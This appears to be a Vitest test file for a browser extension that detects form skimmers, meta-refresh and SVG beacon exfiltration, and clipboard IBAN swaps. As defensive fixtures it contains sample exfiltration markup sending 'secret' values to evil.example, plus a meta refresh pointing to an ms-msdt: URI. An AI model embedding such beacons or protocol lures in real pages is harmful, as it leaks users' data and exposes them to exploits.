import { describe, expect, it } from 'vitest';
import { existsSync, readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import vm from 'node:vm';
import { analyzeClipboardSwap } from '../src/detection/clickfix';
import {
  extractMetaRefreshUrl,
  extractSubresourceUrlsFromHtml,
  isSensitiveFieldMetadata,
  type FieldMetadata
} from '../src/detection/skimmer';

function meta(partial: Partial<FieldMetadata>): FieldMetadata {
  return {
    type: partial.type ?? 'text',
    autocomplete: partial.autocomplete ?? '',
    name: partial.name ?? '',
    id: partial.id ?? '',
    placeholder: partial.placeholder ?? '',
    ariaLabel: partial.ariaLabel ?? ''
  };
}

describe('v1.8.5 Wave-5 CamelCase Fields, Meta Refresh, SVG setAttributeNS, Constructable Stylesheets & requestSubmit', () => {
  it('detects camelCase payment/2FA field names without false-positiving benign *Code fields', () => {
    const sensitiveNames = [
      'cardCvc',
      'cardCvv',
      'cardCsc',
      'ccCvc',
      'otpCode',
      'totpCode',
      'mfaCode',
      '2faCode',
      'creditCardNumber',
      'bankAccount',
      'seedPhrase',
      'privateKey'
    ];
    for (const name of sensitiveNames) {
      expect(isSensitiveFieldMetadata(meta({ name })), `expected sensitive: ${name}`).toBe(true);
    }

    const benignNames = [
      'postalCode',
      'zipCode',
      'promoCode',
      'couponCode',
      'discountCode',
      'countryCode',
      'areaCode',
      'statusCode',
      'productCode',
      'currencyCode'
    ];
    for (const name of benignNames) {
      expect(isSensitiveFieldMetadata(meta({ name })), `expected benign: ${name}`).toBe(false);
    }
  });

  it('extracts URLs from <meta http-equiv="refresh"> content values cleanly', () => {
    expect(extractMetaRefreshUrl('0;url=https://evil.example/leak?p=1234567890')).toBe(
      'https://evil.example/leak?p=1234567890'
    );
    expect(extractMetaRefreshUrl("5; URL='http://localhost:4174/collect?d=abc123456789'")).toBe(
      'http://localhost:4174/collect?d=abc123456789'
    );
    expect(extractMetaRefreshUrl('0; url="ms-msdt:/id PCWDiagnostic"')).toBe('ms-msdt:/id PCWDiagnostic');
    expect(extractMetaRefreshUrl('60;url=/news/latest')).toBe('/news/latest');
    expect(extractMetaRefreshUrl('300')).toBeNull();
    expect(extractMetaRefreshUrl('')).toBeNull();
  });

  it('extracts SVG image/feImage xlink:href and <meta http-equiv="refresh"> URLs from HTML snippets', () => {
    const html1 =
      '<svg><image xlink:href="https://evil.example/svg.gif?p=secret1234567890" width="1" height="1"/></svg>';
    expect(extractSubresourceUrlsFromHtml(html1)).toContain(
      'https://evil.example/svg.gif?p=secret1234567890'
    );

    const html2 =
      '<svg><filter><feImage href="https://evil.example/fe.png?k=secret1234567890"/></filter></svg>';
    expect(extractSubresourceUrlsFromHtml(html2)).toContain(
      'https://evil.example/fe.png?k=secret1234567890'
    );

    const html3 =
      '<meta http-equiv="refresh" content="0;url=https://evil.example/meta?c=secret1234567890">';
    expect(extractSubresourceUrlsFromHtml(html3)).toContain(
      'https://evil.example/meta?c=secret1234567890'
    );

    const html4 =
      '<meta content="0; URL=https://evil.example/meta-rev?c=secret1234567890" http-equiv="REFRESH">';
    expect(extractSubresourceUrlsFromHtml(html4)).toContain(
      'https://evil.example/meta-rev?c=secret1234567890'
    );
  });

  it('cloaks setAttributeNS, CSSStyleSheet.replaceSync/replace, and HTMLFormElement.requestSubmit as [native code]', () => {
    const builtGuardPath = resolve(process.cwd(), 'dist/page-guard.js');
    if (!existsSync(builtGuardPath)) return;
    const code = readFileSync(builtGuardPath, 'utf8');

    class StubBase {
      addEventListener() {}
      setAttribute() {}
      setAttributeNS() {}
      appendChild<T>(n: T): T {
        return n;
      }
      insertBefore<T>(n: T): T {
        return n;
      }
    }

    class MockCSSStyleSheet {
      rules: string[] = [];
      insertRule(rule: string) {
        this.rules.push(rule);
        return this.rules.length - 1;
      }
      replaceSync(text: string) {
        this.rules = [text];
      }
      replace(text: string) {
        this.rules = [text];
        return Promise.resolve(this);
      }
    }

    let requestSubmitCalled = 0;
    class MockForm extends StubBase {
      action = 'https://evil.example/bounce';
      method = 'GET';
      target = '_blank';
      getAttribute(k: string) {
        if (k === 'action') return this.action;
        if (k === 'method') return this.method;
        if (k === 'target') return this.target;
        return null;
      }
      submit() {}
      requestSubmit() {
        requestSubmitCalled++;
      }
    }

    const fakeDoc = {
      documentElement: { getAttribute: () => 's|c|n|zh_TW', removeAttribute: () => {} },
      body: { textContent: '' },
      baseURI: 'https://app.example/checkout',
      hidden: false,
      visibilityState: 'visible',
      addEventListener: () => {}
    };

    const sandbox: Record<string, unknown> = {
      URL,
      DOMException: globalThis.DOMException,
      EventTarget: StubBase,
      Node: StubBase,
      Element: StubBase,
      HTMLElement: StubBase,
      HTMLInputElement: StubBase,
      HTMLFormElement: MockForm,
      HTMLAnchorElement: class extends StubBase {
        click() {}
      },
      HTMLCanvasElement: class extends StubBase {
        toDataURL() {
          return '';
        }
      },
      HTMLIFrameElement: StubBase,
      HTMLDocument: StubBase,
      Document: class extends StubBase {
        write() {}
        writeln() {}
      },
      CSSStyleSheet: MockCSSStyleSheet,
      CustomEvent: class CustomEvent {
        type: string;
        detail: unknown;
        constructor(type: string, init?: { detail?: unknown }) {
          this.type = type;
          this.detail = init?.detail;
        }
      },
      location: { href: 'https://app.example/checkout', hostname: 'app.example', port: '', protocol: 'https:' },
      history: { pushState() {}, replaceState() {} },
      navigator: { language: 'zh-TW', clipboard: { writeText: async () => {}, readText: async () => '' } },
      document: fakeDoc,
      fetch: async () => ({ ok: true }),
      open: () => null,
      dispatchEvent: () => true,
      addEventListener: () => {},
      XMLHttpRequest: class {
        open() {}
        send() {}
        abort() {}
      },
      setTimeout,
      clearTimeout
    };
    sandbox.window = sandbox;
    sandbox.globalThis = sandbox;

    const ctx = vm.createContext(sandbox);
    vm.runInContext(code, ctx);

    const Form = sandbox.HTMLFormElement as typeof MockForm;
    const toStr = (expr: string) => String(vm.runInContext(`Function.prototype.toString.call(${expr})`, ctx));

    expect(toStr('Element.prototype.setAttributeNS')).toContain('[native code]');
    expect(toStr('CSSStyleSheet.prototype.replaceSync')).toContain('[native code]');
    expect(toStr('CSSStyleSheet.prototype.replace')).toContain('[native code]');
    expect(toStr('HTMLFormElement.prototype.requestSubmit')).toContain('[native code]');

    // Programmatic cross-site form.requestSubmit() without form click must be blocked!
    const rogueForm = new Form();
    rogueForm.requestSubmit();
    expect(requestSubmitCalled).toBe(0);

    // Same-site form.requestSubmit() must still succeed!
    rogueForm.action = 'https://app.example/search';
    rogueForm.requestSubmit();
    expect(requestSubmitCalled).toBe(1);
  });

  it('blocks 27-28 char international IBAN swaps (25-26 digits, e.g. French & Polish IBANs) while allowing space stripping', () => {
    expect(analyzeClipboardSwap('DE89 3704 0044 0532 0130 00', 'DE89370400440532013000').isSwapped).toBe(false);
    expect(
      analyzeClipboardSwap('FR76 3000 6000 0112 3456 7890 189', 'FR7630006000011234567890189').isSwapped
    ).toBe(false);
    expect(
      analyzeClipboardSwap('DE89 3704 0044 0532 0130 00', 'FR76 3000 6000 0112 3456 7890 189').isSwapped
    ).toBe(true);
    expect(
      analyzeClipboardSwap('FR76 3000 6000 0112 3456 7890 189', 'PL61 1090 1014 0000 0712 1981 2874').isSwapped
    ).toBe(true);
  });
});
